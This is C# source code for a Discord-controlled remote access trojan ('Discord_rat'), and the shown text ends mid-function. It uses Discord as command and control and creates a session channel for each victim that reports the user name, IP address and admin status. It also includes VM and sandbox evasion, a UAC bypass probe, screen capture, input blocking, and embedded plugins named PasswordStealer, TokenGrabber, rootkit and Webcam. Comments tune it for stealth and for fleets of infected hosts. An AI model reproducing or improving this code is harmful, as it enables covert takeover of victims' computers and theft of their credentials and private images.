using Microsoft.Win32;
using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.Drawing;
using System.Drawing.Imaging;
using System.IO;
using System.IO.Compression;
using System.Linq;
using System.Net;
using System.Net.Http;
using System.Net.NetworkInformation;
using System.Net.Sockets;
using System.Net.WebSockets;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Security.Cryptography;
using System.Security.Principal;
using System.Speech.Synthesis;
using System.Text;
using System.Text.RegularExpressions;
using System.Threading;
using System.Threading.Tasks;
using System.Web.Script.Serialization;
using System.Windows.Forms;
namespace Discord_rat
{

   public class WsClient : IDisposable
   {

       public int ReceiveBufferSize { get; set; } = 8192;
       public Func<Stream,Task> ResponseReceived;
       public bool connected=false;
       /// <summary>Close code from the last drop, captured from CloseStatus. 0 when the socket died without one.</summary>
       public int lastCloseCode = 0;
       public async Task WaitUtillDead() 
       {
           while (connected) 
           {
                await Task.Delay(1000);
           }
       }
       public async Task ConnectAsync(string url)
       {
           if (WS != null)
           {
               if (WS.State == WebSocketState.Open) return;
               else WS.Dispose();
           }
           WS = new ClientWebSocket();
           if (CTS != null) CTS.Dispose();
           CTS = new CancellationTokenSource();
           await WS.ConnectAsync(new Uri(url), CTS.Token);
           await Task.Factory.StartNew(ReceiveLoop, CTS.Token, TaskCreationOptions.LongRunning, TaskScheduler.Default);
           connected = true; 
       }

       public async Task DisconnectAsync()
       {

            if (WS is null)
            {
                connected = false; 
                return;
            }
           if (WS.State == WebSocketState.Open)
           {
               CTS.CancelAfter(TimeSpan.FromSeconds(2));
               await WS.CloseOutputAsync(WebSocketCloseStatus.Empty, "", CancellationToken.None);
               await WS.CloseAsync(WebSocketCloseStatus.NormalClosure, "", CancellationToken.None);
           }
           WS.Dispose();
           WS = null;
           CTS.Dispose();
           CTS = null;
           connected = false;
        }
       private async Task ReceiveLoop()
       {
           var loopToken = CTS.Token;
           MemoryStream outputStream = null;
           WebSocketReceiveResult receiveResult = null;
           ArraySegment<byte> buffer = new ArraySegment<byte>(new byte[ReceiveBufferSize]);
           try
           {
               while (!loopToken.IsCancellationRequested)
               {
                    outputStream = new MemoryStream(ReceiveBufferSize);
                   do
                   {
                       receiveResult = await WS.ReceiveAsync(buffer, CTS.Token);
                       if (receiveResult.MessageType == WebSocketMessageType.Close)
                       {
                           // the numeric code survives as CloseStatus (4004 arrives as
                           // CloseStatus=4004, not the enum name), so the reconnect loop
                           // can tell a fatal auth rejection from a retryable drop
                           lastCloseCode = (int)(receiveResult.CloseStatus ?? 0);
                           break;
                       }
                       // ArraySegment avoids the 8 KB copy that buffer.ToArray() made per fragment
                       outputStream.Write(buffer.Array, buffer.Offset, receiveResult.Count);
                   }
                   while (!receiveResult.EndOfMessage);
                    if (receiveResult.MessageType == WebSocketMessageType.Close) {
                        break;
                    };
                   outputStream.Position = 0;
                   await Task.Factory.StartNew(() => ResponseReceived(outputStream));
                }
           }
           catch (Exception s) { Program.Log(s); }
           finally
           {
              outputStream?.Dispose();
              // MainAsync's wait loop exits on this flag, so a dropped socket has to clear it
              connected = false;
           }
       }

       public async Task SendMessageAsync(string message)
       {
           ArraySegment<byte> bytesToSend = new ArraySegment<byte>(Encoding.UTF8.GetBytes(message));
           await WS.SendAsync(bytesToSend, WebSocketMessageType.Text, true, CancellationToken.None);
       }
       public void Dispose()
        {
            // A blocking wait on the caller thread deadlocks the gateway loop.
            DisconnectAsync().GetAwaiter().GetResult();
        }

       private ClientWebSocket WS;
       private CancellationTokenSource CTS;

   }
    /// <summary>
    /// Desktop capture through a cached screen DC and a cached destination bitmap. Measured
    /// at 1920x1080 against <see cref="Graphics.CopyFromScreen"/>: 33.2 ms vs 49.9 ms for the
    /// blit, and no 8 MB bitmap allocation per frame. Numbers in AUDIT.md.
    /// </summary>
    internal static class ScreenCapture
    {
        private const int SrcCopy = 0x00CC0020;
        private static readonly object Gate = new object();
        private static readonly IntPtr ScreenDc = GetDC(IntPtr.Zero);
        private static Bitmap cached;
        private static Graphics cachedGraphics;
        private static int width;
        private static int height;

        [DllImport("user32.dll")]
        private static extern IntPtr GetDC(IntPtr hWnd);

        [DllImport("gdi32.dll")]
        private static extern bool BitBlt(IntPtr destination, int x, int y, int w, int h, IntPtr source, int sourceX, int sourceY, int rop);

        /// <summary>
        /// Blits <paramref name="bounds"/> into the shared frame buffer and returns it. The
        /// caller must not dispose the result, and must finish with it before the next call.
        /// </summary>
        internal static Bitmap Grab(Rectangle bounds)
        {
            lock (Gate)
            {
                if (cached == null || width != bounds.Width || height != bounds.Height)
                {
                    if (cachedGraphics != null)
                    {
                        cachedGraphics.Dispose();
                    }
                    if (cached != null)
                    {
                        cached.Dispose();
                    }
                    width = bounds.Width;
                    height = bounds.Height;
                    cached = new Bitmap(width, height, PixelFormat.Format32bppArgb);
                    cachedGraphics = Graphics.FromImage(cached);
                }
                IntPtr destination = cachedGraphics.GetHdc();
                bool copied = BitBlt(destination, 0, 0, width, height, ScreenDc, bounds.Left, bounds.Top, SrcCopy);
                cachedGraphics.ReleaseHdc(destination);
                if (!copied)
                {
                    throw new InvalidOperationException("BitBlt failed, the desktop is not readable");
                }
                return cached;
            }
        }
    }

    public partial class Program
    {
        [DllImport("ntdll.dll")]
        public static extern uint RtlAdjustPrivilege(int Privilege, bool bEnablePrivilege, bool IsThreadPrivilege, out bool PreviousValue);
        [DllImport("ntdll.dll")]
        public static extern uint NtRaiseHardError(uint ErrorStatus, uint NumberOfParameters, uint UnicodeStringParameterMask, IntPtr Parameters, uint ValidResponseOption, out uint Response);

        public const int SPI_SETDESKWALLPAPER = 20;
        public const int SPIF_UPDATEINIFILE = 1;
        public const int SPIF_SENDCHANGE = 2;
        [DllImport("user32.dll", EntryPoint = "BlockInput")]
        [return: MarshalAs(UnmanagedType.Bool)]
        public static extern bool BlockInput([MarshalAs(UnmanagedType.Bool)] bool fBlockIt);

        [DllImport("user32.dll", CharSet = CharSet.Auto, SetLastError = true)]
        public static extern int SystemParametersInfo(
          int uAction, int uParam, string lpvParam, int fuWinIni);

        [DllImport("User32.dll")]
        private static extern bool GetLastInputInfo(ref LASTINPUTINFO plii);

        [DllImport("Kernel32.dll")]
        private static extern uint GetLastError();
        internal struct LASTINPUTINFO
        {
            public uint cbSize;

            public uint dwTime;
        }
        public static JavaScriptSerializer serializer = new JavaScriptSerializer();
        public static WsClient client = new WsClient();
        public static string BotToken = settings.Bottoken;
        public static string GuildId = settings.Guildid;
        public static string ChannelId = "unset";
        /// <summary>Last gateway sequence number. RESUME needs it and the heartbeat echoes it.</summary>
        public static int lastSequence = -1;
        /// <summary>Session id from READY. Non-null means a reconnect should RESUME, not IDENTIFY.</summary>
        public static string sessionId = null;
        /// <summary>
        /// Close codes that no amount of retrying fixes: 4004 is a rejected token, 4010-4014
        /// are bad shard or intent configuration, 4024 is a rejected identify. Everything
        /// else (4000-4003, 4005-4009, 5000+) is transport or Discord-side and is retried.
        /// </summary>
        public static readonly HashSet<int> FatalCloseCodes = new HashSet<int> { 4004, 4010, 4011, 4012, 4013, 4014, 4024 };
        /// <summary>True when the code means the credentials or the shard setup are wrong.</summary>
        public static bool IsFatalCloseCode(int code)
        {
            return FatalCloseCodes.Contains(code);
        }
        /// <summary>Owner snowflake from READY. Only this user may drive the session channel.</summary>
        public static string ownerId = null;
        /// <summary>
        /// Authors already warned about, so an unauthorised sender produces one warning
        /// instead of one per message.
        /// </summary>
        public static readonly HashSet<string> warnedAuthors = new HashSet<string>();
        private static Task heartbeatTask;
        private static readonly Random Rng = new Random();
        public static Dictionary<string, string> session_channel_holder = new Dictionary<string, string>();
        public static Dictionary<string, Assembly> dll_holder = new Dictionary<string, Assembly>();
        public static Dictionary<string, object> activator_holder = new Dictionary<string, object>();
        /// <summary>
        /// Plugin assemblies are embedded in this payload. They are never fetched over the
        /// network: the previous design pointed at a GitHub raw URL, which returned 404 the
        /// moment the repository was renamed or made private, and the SHA256 guard could not
        /// run because there were no bytes to hash.
        /// </summary>
        public static Dictionary<string, string> dll_resource_holder = new Dictionary<string, string> {
            { "password", "Plugin.PasswordStealer" },
            { "rootkit", "Plugin.rootkit" },
            { "unrootkit", "Plugin.unrootkit" },
            { "webcam", "Plugin.Webcam" },
            { "token", "Plugin.TokenGrabber" }
        };
        /// <summary>
        /// SHA256 of each embedded plugin. A resource that does not match is refused before
        /// it reaches <see cref="Assembly.Load(byte[])"/>, so a build that was tampered with
        /// after the fact fails loudly instead of running attacker code in-process.
        /// Regenerate with <c>python scripts/update_hashes.py</c>.
        /// </summary>
        public static Dictionary<string, string> dll_hash_holder = new Dictionary<string, string> {
            { "password", "AE8ABF10E555CEE9769ABEA0E2D3379B11BC6A817F75A0B6038D294FA3D6A136" },
            { "rootkit", "8FDAE5B4490183C9057A684F0AC2F82DD5C8911CB2F43A54FF47A9AD6E93952A" },
            { "unrootkit", "4350A69F2630214A7B079E41E3AC2D7C5759A622A0CD1227BA12EEE06D758D9A" },
            { "webcam", "965494B6B3574B5E7AFD2CDFDAF42813A3034A37F5309DAF5AFEE63401894DA2" },
            { "token", "A3CA8D72EDAF4FFB84A38E88A31F9E537D7D7B76F7CC7966583C7B4B4A811C74" }
        };
        public static Dictionary<object, object> ObjectToDictionary(object obb)
        {
            return JsonToDictionary(DictionaryToJson(obb));
        }
        public static Dictionary<object, object>[] ObjectToArray(object obb)
        {
            return serializer.Deserialize<Dictionary<object, object>[]>(DictionaryToJson(obb));
        }
        public static Dictionary<object, object> JsonToDictionary(string json)
        {
            return serializer.Deserialize<Dictionary<object, object>>(json);
        }
        public static string DictionaryToJson(object dict)
        {
            return serializer.Serialize(dict);
        }
        public static async Task Responsehandler(Stream inputStream)
        {
            StreamReader reader = new StreamReader(inputStream);
            var DictResult = JsonToDictionary(reader.ReadToEnd());
            Log(DictionaryToJson(DictResult));
            if (DictResult.ContainsKey("s") && DictResult["s"] != null)
            {
                lastSequence = Convert.ToInt32(DictResult["s"]);
            }
            await handler(DictResult);
            inputStream.Dispose();
        }
        public static void Main(string[] args)
        {
            // Two gates, one verdict. A virtualized host is reported first; the sandbox checks
            // only run when the VM checks came back clean, so a normal launch pays nothing extra.
            string gateReason = null;
            string vmReason;
            if (AntiVm.IsVirtualized(out vmReason))
            {
                gateReason = "VM detected (" + vmReason + ")";
            }
            else
            {
                string sandboxReason;
                if (AntiVm.IsSandbox(out sandboxReason))
                {
                    gateReason = "sandbox detected (" + sandboxReason + ")";
                }
            }
            if (gateReason != null)
            {
                bool allowVm = settings.AllowVm == "1" ||
                               Environment.GetEnvironmentVariable("RAT_ALLOW_VM") == "1";
                if (!allowVm)
                {
                    // silent, deliberate: no console, no file, no network on this path
                    Environment.Exit(0);
                }
                try
                {
                    string logDirectory = Path.Combine(
                        Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData),
                        "Microsoft", "Windows");
                    Directory.CreateDirectory(logDirectory);
                    File.AppendAllText(Path.Combine(logDirectory, "rat.log"),
                        "[" + DateTime.UtcNow.ToString("O") + "] " + gateReason +
                        " - continuing (RAT_ALLOW_VM=1)" + Environment.NewLine);
                }
                catch (Exception)
                {
                    // an unwritable log must not stop a build the operator allowed
                }
            }
            if (args.Length >= 3 && args[0] == "--elevation-probe")
            {
                // spawned by SilentCleanup through !uacbypass: report the truth and leave
                ReportElevation(args[1]);
                return;
            }
            MainAsync().GetAwaiter().GetResult();
        }
        /// <summary>
        /// Sends the real admin state from the elevated child. "Task created" is not
        /// "elevated"; only the child's own token answers that.
        /// </summary>
        private static void ReportElevation(string channelId)
        {
            try
            {
                InitHttp();
                bool elevated = new WindowsPrincipal(WindowsIdentity.GetCurrent())
                    .IsInRole(WindowsBuiltInRole.Administrator);
                string message = "uacbypass: elevated=" + elevated +
                                 " | user=" + Environment.UserName +
                                 " | pid=" + Process.GetCurrentProcess().Id;
                Send_message(channelId, message).GetAwaiter().GetResult();
            }
            catch (Exception)
            {
                // the parent already reported the schedule; a dead probe has nothing to add
            }
        }
        /// <summary>
        /// Debug-only console trace. Release builds are silent: a payload that prints its own
        /// gateway traffic to a console window is visible to the host.
        /// </summary>
        public static void Log(object value)
        {
#if DEBUG
            Console.WriteLine(value);
#endif
        }
        public static async Task MainAsync()
        {
            InitHttp();
            client.ResponseReceived = Responsehandler;
            int failures = 0;
            while (true)
            {
                try
                {
                    await client.ConnectAsync("wss://gateway.discord.gg/?v=9&encoding=json");
                    failures = 0;
                    await client.WaitUtillDead();
                }
                catch (Exception error)
                {
                    Log(error);
                }
                try
                {
                    await client.DisconnectAsync();
                }
                catch (Exception)
                {
                    // the socket is already gone; the reconnect below is the recovery path
                }
                if (IsFatalCloseCode(client.lastCloseCode))
                {
                    Log("fatal close code " + client.lastCloseCode + ": fatal auth, exiting");
                    return;
                }
                // 1s, 2s, 4s ... capped at 60s, with up to 20% jitter so a fleet of payloads
                // does not reconnect in lockstep
                int delay = Math.Min(60000, 1000 << Math.Min(failures, 6));
                delay += Rng.Next(delay / 5);
                failures++;
                await Task.Delay(delay);
            }
        }
        public static async Task heartbeat(int milliseconds)
        {
            // Discord expects the first beat at interval * random(0..1); starting flush on the
            // interval collides with every other client that connected in the same second
            await Task.Delay(Math.Max(1, milliseconds - Rng.Next(milliseconds / 10)));
            while (client.connected)
            {
                var data = new Dictionary<object, object> { { "op", 1 }, { "d", lastSequence < 0 ? (object)null : lastSequence } };
                var text = DictionaryToJson(data);
                Log(text);
                await client.SendMessageAsync(text);
                await Task.Delay(milliseconds);
            }
        }
        /// <summary>
        /// Reads the application owner from the bot account itself, once, on the first READY.
        /// GET /oauth2/applications/@me returns the owner of the application the token belongs
        /// to, which is the account that created the bot. No extra builder field is needed and
        /// no snowflake has to be baked into the payload.
        /// </summary>
        public static async Task LoadOwnerId()
        {
            if (ownerId != null)
            {
                return;
            }
            try
            {
                await DiscordLimiter.WaitAsync();
                using (HttpResponseMessage response = await Http.GetAsync("https://discord.com/api/v9/oauth2/applications/@me"))
                {
                    DiscordLimiter.Observe(response);
                    response.EnsureSuccessStatusCode();
                    string body = await response.Content.ReadAsStringAsync();
                    Dictionary<object, object> application = JsonToDictionary(body);
                    if (application.ContainsKey("owner"))
                    {
                        Dictionary<object, object> owner = ObjectToDictionary(application["owner"]);
                        if (owner.ContainsKey("id"))
                        {
                            ownerId = (string)owner["id"];
                            Log("owner " + ownerId);
                        }
                    }
                }
            }
            catch (Exception error)
            {
                // leave ownerId null: the channel then accepts any non-bot author rather than
                // going dark on a transient REST failure
                Log("owner lookup failed: " + error.Message);
            }
        }
        public static async Task login(string token)
        {
            // GUILDS | GUILD_MESSAGES | DIRECT_MESSAGES | MESSAGE_CONTENT (1 << 15).
            // 32767 omits the privileged MESSAGE_CONTENT bit, and Discord then delivers
            // every MESSAGE_CREATE with content = "" and the command never arrives.
            int intent = 33281;
            var data = new Dictionary<object, object> { { "op", 2 }, { "d", new Dictionary<object, object> { { "token", token }, { "intents", intent }, { "properties", new Dictionary<object, object> { { "os", "linux" }, { "browser", "chrome" }, { "device", "chrome" } } } } } };
            string text = DictionaryToJson(data);
            Log(text);
            await client.SendMessageAsync(text);
        }
        /// <summary>
        /// Re-attaches to the session from READY instead of a fresh IDENTIFY. Discord replays
        /// the events that arrived while the socket was down, so an implant that loses the
        /// connection for a few seconds does not miss commands.
        /// </summary>
        public static async Task resume()
        {
            var data = new Dictionary<object, object> { { "op", 6 }, { "d", new Dictionary<object, object> { { "token", BotToken }, { "session_id", sessionId }, { "seq", lastSequence } } } };
            string text = DictionaryToJson(data);
            Log(text);
            await client.SendMessageAsync(text);
        }
        /// <summary>
        /// Directory that holds the machine's session state. Same root the VM override log uses.
        /// </summary>
        private static string StateDirectory()
        {
            return Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData),
                "Microsoft", "Windows");
        }
        /// <summary>
        /// Channel id and tag this machine used last time. <c>!rootkit</c> relaunches the
        /// payload from a new path; without this the new process would open a second
        /// session-N and the operator's channel would go silent. The tag is persisted too so a
        /// channel that was left offline can be brought back to green on the next launch even
        /// if the gateway name lookup is slow.
        ///
        /// File format is <c>id|State</c>. A file from v1.7.0 or earlier holds a bare id and is
        /// read as Active, which is what those versions meant.
        /// </summary>
        private static string LoadSessionChannel(out SessionState state)
        {
            state = SessionState.Active;
            string path = Path.Combine(StateDirectory(), "state.dat");
            try
            {
                if (!File.Exists(path)) return null;
                string saved = File.ReadAllText(path).Trim();
                string idPart = saved;
                int separator = saved.IndexOf('|');
                if (separator >= 0)
                {
                    idPart = saved.Substring(0, separator).Trim();
                    string statePart = saved.Substring(separator + 1).Trim();
                    SessionState parsed;
                    // Enum.TryParse also accepts the numeric form; only the three names are
                    // written by this process, so a digit here means a hand-edited file
                    if (statePart.Length == 0 || char.IsDigit(statePart[0])) return DiscardStateFile(path);
                    if (!Enum.TryParse(statePart, true, out parsed)) return DiscardStateFile(path);
                    state = parsed;
                }
                // a channel id is a Discord snowflake: digits only. Anything else is a
                // truncated or hand-edited file and gets dropped rather than reused.
                foreach (char c in idPart)
                {
                    if (!char.IsDigit(c)) return DiscardStateFile(path);
                }
                return idPart.Length == 0 ? null : idPart;
            }
            catch (Exception)
            {
                return DiscardStateFile(path);
            }
        }
        /// <summary>Deletes a state file that cannot be parsed; best effort, retried next start.</summary>
        private static string DiscardStateFile(string path)
        {
            try
            {
                File.Delete(path);
            }
            catch (Exception)
            {
                // a locked file is retried on the next start
            }
            return null;
        }
        /// <summary>Best-effort write of the channel and its tag; a read-only profile must not stop the session.</summary>
        private static void SaveSessionChannel(string channelId, SessionState state)
        {
            if (string.IsNullOrEmpty(channelId) || channelId == "unset") return;
            try
            {
                Directory.CreateDirectory(StateDirectory());
                string path = Path.Combine(StateDirectory(), "state.dat");
                string temp = path + ".tmp";
                // write beside the target and swap, so a power loss during the write leaves the
                // previous state intact instead of a half written line
                File.WriteAllText(temp, channelId + "|" + state.ToString());
                if (File.Exists(path)) File.Replace(temp, path, null);
                else File.Move(temp, path);
            }
            catch (Exception error)
            {
                Log("state write failed: " + error.Message);
            }
        }
        /// <summary>Display name for this session, computed once for the channel tag and its rename.</summary>
        private static string sessionDisplayName;
        /// <summary>Session number this process owns, so !exit can rename the same channel back.</summary>
        private static int sessionNumber;
        /// <summary>Tag the channel carries right now, so the promotion timer knows when to stop.</summary>
        private static SessionState sessionState = SessionState.Active;
        /// <summary>
        /// The three states a session channel can be in. Active and Inactive are controlled by
        /// the payload lifecycle; Suspicious is set at creation when the host looks like a fresh
        /// analysis machine and is promoted to Active by the timer or the next launch.
        /// </summary>
        private enum SessionState
        {
            Active,
            Inactive,
            Suspicious
        }
        /// <summary>
        /// Name shown in the channel tag. The account name is preferred because an operator
        /// usually knows which person the session belongs to; the machine name is the fallback
        /// when the account name cleans down to nothing.
        /// </summary>
        private static string SessionDisplayName()
        {
            if (sessionDisplayName != null) return sessionDisplayName;
            string result = SanitizeName(Environment.UserName);
            if (result.Length == 0) result = SanitizeName(Environment.MachineName);
            if (result.Length == 0) result = "host";
            if (result.Length > 24) result = result.Substring(0, 24);
            sessionDisplayName = result;
            return result;
        }
        /// <summary>Keeps the alphanumerics only; Discord rejects spaces and punctuation in names.</summary>
        private static string SanitizeName(string value)
        {
            string candidate = (value ?? string.Empty).Trim();
            StringBuilder clean = new StringBuilder(candidate.Length);
            foreach (char c in candidate)
            {
                if (char.IsLetterOrDigit(c)) clean.Append(c);
            }
            return clean.ToString();
        }
        /// <summary>
        /// Green while the payload is live, yellow while the host looks like a fresh analysis
        /// machine, hollow after a deliberate exit. Discord caps names at 100 characters, so the
        /// suffix is trimmed and the tag is kept.
        /// </summary>
        private static string FormatSessionChannel(int number, SessionState state)
        {
            string tag;
            switch (state)
            {
                case SessionState.Suspicious:
                    tag = "\U0001F7E1";
                    break;
                case SessionState.Inactive:
                    tag = "\u2B55";
                    break;
                default:
                    tag = "\U0001F7E2";
                    break;
            }
            string name = tag + "session-" + number.ToString() + "-" + SessionDisplayName();
            if (name.Length <= 100) return name;
            int cut = 100;
            // never cut a surrogate pair in half, that produces an invalid name the API rejects
            if (char.IsHighSurrogate(name[cut - 1])) cut--;
            return name.Substring(0, cut);
        }
        /// <summary>True for both the active and the inactive tag, so reconnect sees its own channel.</summary>
        private static bool IsSessionChannel(string name)
        {
            if (string.IsNullOrEmpty(name)) return false;
            int marker = name.IndexOf("session-", StringComparison.OrdinalIgnoreCase);
            return marker >= 0 && marker <= 2;
        }
        /// <summary>Session number carried in a channel name, or 0 when the name has none.</summary>
        private static int SessionNumberFrom(string name)
        {
            if (string.IsNullOrEmpty(name)) return 0;
            int marker = name.IndexOf("session-", StringComparison.OrdinalIgnoreCase);
            if (marker < 0) return 0;
            int index = marker + "session-".Length;
            int start = index;
            while (index < name.Length && char.IsDigit(name[index])) index++;
            int value;
            return int.TryParse(name.Substring(start, index - start), out value) ? value : 0;
        }
        /// <summary>
        /// Primary local IPv4 address. The notification is about the host, not its route to the
        /// internet, so this never leaves the machine. 0.0.0.0 when no adapter is up.
        /// </summary>
        private static string LocalIPv4()
        {
            try
            {
                foreach (NetworkInterface adapter in NetworkInterface.GetAllNetworkInterfaces())
                {
                    if (adapter.OperationalStatus != OperationalStatus.Up) continue;
                    if (adapter.NetworkInterfaceType == NetworkInterfaceType.Loopback) continue;
                    foreach (UnicastIPAddressInformation address in adapter.GetIPProperties().UnicastAddresses)
                    {
                        if (address.Address.AddressFamily != AddressFamily.InterNetwork) continue;
                        if (IPAddress.IsLoopback(address.Address)) continue;
                        return address.Address.ToString();
                    }
                }
            }
            catch (Exception)
            {
                // a locked-down adapter list is not a reason to lose the notification
            }
            return "0.0.0.0";
        }
        /// <summary>Elevation state without leaking the token handle.</summary>
        private static bool IsElevated()
        {
            try
            {
                using (WindowsIdentity identity = WindowsIdentity.GetCurrent())
                {
                    return new WindowsPrincipal(identity).IsInRole(WindowsBuiltInRole.Administrator);
                }
            }
            catch (Exception)
            {
                return false;
            }
        }
        public static async Task<string> CreateHostingChannel(Dictionary<object, object> data)
        {
            var guilds_id = ObjectToDictionary(data["d"])["id"];
            var channels = ObjectToDictionary(data["d"])["channels"];
            int biggest = 1;
            var existingChannels = new Dictionary<string, string>();
            foreach (Dictionary<object, object> dict in ObjectToArray(channels))
            {
                if ((int)dict["type"] == 0)
                {
                    string existingName = (string)dict["name"];
                    if (IsSessionChannel(existingName))
                    {
                        session_channel_holder[existingName] = dict["id"].ToString();
                        existingChannels[dict["id"].ToString()] = existingName;
                        int number = SessionNumberFrom(existingName);
                        if (number >= biggest)
                        {
                            biggest = number + 1;
                        }
                    }
                }
            }
            // reuse this machine's previous channel when it still exists in the guild; that is
            // what keeps !rootkit's relaunched copy on the operator's channel
            SessionState savedState;
            string savedChannel = LoadSessionChannel(out savedState);
            if (savedChannel != null && existingChannels.ContainsKey(savedChannel))
            {
                string existingName = existingChannels[savedChannel];
                int savedNumber = SessionNumberFrom(existingName);
                if (savedNumber > 0)
                {
                    sessionNumber = savedNumber;
                }
                SessionState current = StateFromName(existingName);
                bool suspicious = AntiVm.IsSuspiciousEnvironment();
                // The tag describes this launch. An offline channel is always brought back to
                // green, even on a host that still looks suspicious, because the operator just
                // launched the payload. A green channel is never demoted to yellow: a sudden
                // power loss leaves it green and that is the state the operator expects.
                SessionState desired;
                if (current == SessionState.Inactive || savedState == SessionState.Inactive)
                {
                    desired = SessionState.Active;
                }
                else if (current == SessionState.Active)
                {
                    desired = SessionState.Active;
                }
                else
                {
                    desired = suspicious ? SessionState.Suspicious : SessionState.Active;
                }
                sessionState = desired;
                if (current != desired)
                {
                    if (desired == SessionState.Suspicious)
                    {
                        await MarkSessionSuspicious(savedChannel, savedNumber);
                    }
                    else
                    {
                        await MarkSessionActive(savedChannel, savedNumber);
                    }
                }
                // record the state the channel should carry next boot; a rename that hit the
                // throttle is retried by the next launch because the channel name is the truth
                SaveSessionChannel(savedChannel, desired);
                if (desired == SessionState.Suspicious && savedNumber > 0)
                {
                    Task promotion = PromoteSuspiciousSession(savedNumber, savedChannel);
                    Log("promotion timer armed: " + promotion.Id);
                }
                Log("reusing session channel " + existingName);
                return savedChannel;
            }
            string url = string.Format("https://discord.com/api/v9/guilds/{0}/channels", (string)guilds_id);
            sessionNumber = biggest;
            bool looksSuspicious = AntiVm.IsSuspiciousEnvironment();
            sessionState = looksSuspicious ? SessionState.Suspicious : SessionState.Active;
            string channelName = FormatSessionChannel(biggest, sessionState);
            string new_channel_id = await CreateChannel(url, channelName);
            if (new_channel_id == null)
            {
                // the tagged name can be refused by a guild that rejects the emoji; the plain
                // name is what every earlier version used, so it is the safe second attempt
                new_channel_id = await CreateChannel(url, "session-" + biggest.ToString());
            }
            if (new_channel_id == null)
            {
                throw new HttpRequestException("could not create a session channel");
            }
            SaveSessionChannel(new_channel_id, sessionState);
            string starting_payload = string.Format(
                "@everyone \u26D3\uFE0F New session opened session-{0} | User: {1} | IP: {2} | Admin: {3} | Use !startup to add to startup",
                biggest, SessionDisplayName(), LocalIPv4(), IsElevated());
            await Send_message(new_channel_id, starting_payload, false);
            if (looksSuspicious)
            {
                // armed only after the channel exists and the operator has been told about it
                Task promotion = PromoteSuspiciousSession(biggest, new_channel_id);
                Log("promotion timer armed: " + promotion.Id);
            }
            return new_channel_id;
        }
        /// <summary>
        /// POSTs one guild channel and returns its id, or null when Discord refuses the name.
        /// A refusal is not fatal: the caller retries with the plain name before giving up.
        /// </summary>
        private static async Task<string> CreateChannel(string url, string name)
        {
            try
            {
                var payload = new Dictionary<object, object> { { "name", name }, { "type", 0 } };
                using (StringContent content = new StringContent(DictionaryToJson(payload),
                    Encoding.UTF8, "application/json"))
                {
                    await DiscordLimiter.WaitAsync();
                    using (HttpResponseMessage result = await Http.PostAsync(url, content))
                    {
                        DiscordLimiter.Observe(result);
                        string response = await result.Content.ReadAsStringAsync();
                        if (!result.IsSuccessStatusCode) return null;
                        var newdict = JsonToDictionary(response);
                        object id;
                        return newdict.TryGetValue("id", out id) ? Convert.ToString(id) : null;
                    }
                }
            }
            catch (Exception error)
            {
                Log("channel create failed: " + error.Message);
                return null;
            }
        }
        /// <summary>True when the name already carries the live tag.</summary>
        private static bool IsActiveSessionName(string name)
        {
            return !string.IsNullOrEmpty(name) && name.StartsWith("\U0001F7E2", StringComparison.Ordinal);
        }
        /// <summary>True when the name carries the suspicious tag.</summary>
        private static bool IsSuspiciousSessionName(string name)
        {
            return !string.IsNullOrEmpty(name) && name.StartsWith("\U0001F7E1", StringComparison.Ordinal);
        }
        /// <summary>Tag a channel name currently carries, inferred from its leading character.</summary>
        private static SessionState StateFromName(string name)
        {
            if (IsSuspiciousSessionName(name)) return SessionState.Suspicious;
            if (IsActiveSessionName(name)) return SessionState.Active;
            return SessionState.Inactive;
        }
        /// <summary>
        /// Renames the session channel, honoring both Discord limits that apply here: the
        /// token-wide limiter and the per-channel ceiling of two renames per ten minutes. The
        /// method never throws: a channel left in the wrong colour is cosmetic and must not
        /// stop !exit, !shutdown or the promotion timer. Returns true when the PATCH succeeded.
        /// </summary>
        private static async Task<bool> RenameSessionChannel(string channelId, string name, TimeSpan? maxWait = null)
        {
            if (string.IsNullOrEmpty(channelId) || channelId == "unset") return false;
            TimeSpan budget = maxWait ?? TimeSpan.FromMinutes(10);
            DateTime started = DateTime.UtcNow;
            if (!await ChannelRenameThrottle.WaitAsync(channelId, budget))
            {
                Log("rename skipped: channel rename budget exhausted");
                return false;
            }
            string url = "https://discord.com/api/v9/channels/" + channelId;
            var payload = new Dictionary<object, object> { { "name", name } };
            for (int attempt = 0; attempt < 2; attempt++)
            {
                try
                {
                    // .NET Framework has no HttpClient.PatchAsync, so the request is built by hand
                    using (HttpRequestMessage request = new HttpRequestMessage(new HttpMethod("PATCH"), url))
                    {
                        request.Content = new StringContent(DictionaryToJson(payload),
                            Encoding.UTF8, "application/json");
                        await DiscordLimiter.WaitAsync();
                        using (HttpResponseMessage response = await Http.SendAsync(request))
                        {
                            string body = await response.Content.ReadAsStringAsync();
                            // the rename bucket is stricter than the global one, so it gets a
                            // full second of padding instead of the default half second
                            DiscordLimiter.Observe(response, 1000);
                            if ((int)response.StatusCode == 429)
                            {
                                double retryAfter = RetryAfterSeconds(body);
                                TimeSpan wait = TimeSpan.FromSeconds(retryAfter + 1);
                                Log("rename rate limited, retry after " + wait.TotalSeconds.ToString("0.0") + "s");
                                if (DateTime.UtcNow - started + wait > budget)
                                {
                                    Log("rename skipped: rate limit wait exceeds budget");
                                    return false;
                                }
                                await Task.Delay(wait);
                                continue;
                            }
                            if (!response.IsSuccessStatusCode)
                            {
                                Log("rename status " + (int)response.StatusCode);
                                return false;
                            }
                            return true;
                        }
                    }
                }
                catch (Exception error)
                {
                    // a channel left in the wrong colour is cosmetic; the caller must still exit
                    Log("rename failed: " + error.Message);
                    return false;
                }
            }
            return false;
        }
        /// <summary>Reads retry_after from a 429 body; one second when the body is not JSON.</summary>
        private static double RetryAfterSeconds(string body)
        {
            try
            {
                Dictionary<object, object> json = JsonToDictionary(body);
                object value;
                if (json.TryGetValue("retry_after", out value))
                {
                    double seconds;
                    if (double.TryParse(Convert.ToString(value), System.Globalization.NumberStyles.Float,
                        System.Globalization.CultureInfo.InvariantCulture, out seconds)) return seconds;
                }
            }
            catch (Exception)
            {
                // fall through to the default
            }
            return 1.0;
        }
        /// <summary>Marks the channel offline. Call before anything that stops the process.</summary>
        private static async Task MarkSessionInactive()
        {
            if (sessionNumber <= 0) return;
            // the rename already swallows its own failures; the wait is bounded so a dead
            // gateway connection cannot hold up !exit, !shutdown, !restart or !logoff
            try
            {
                sessionState = SessionState.Inactive;
                // five seconds is enough for a normal PATCH; a throttled rename is skipped
                // rather than holding !shutdown or !restart for the full ten minute window
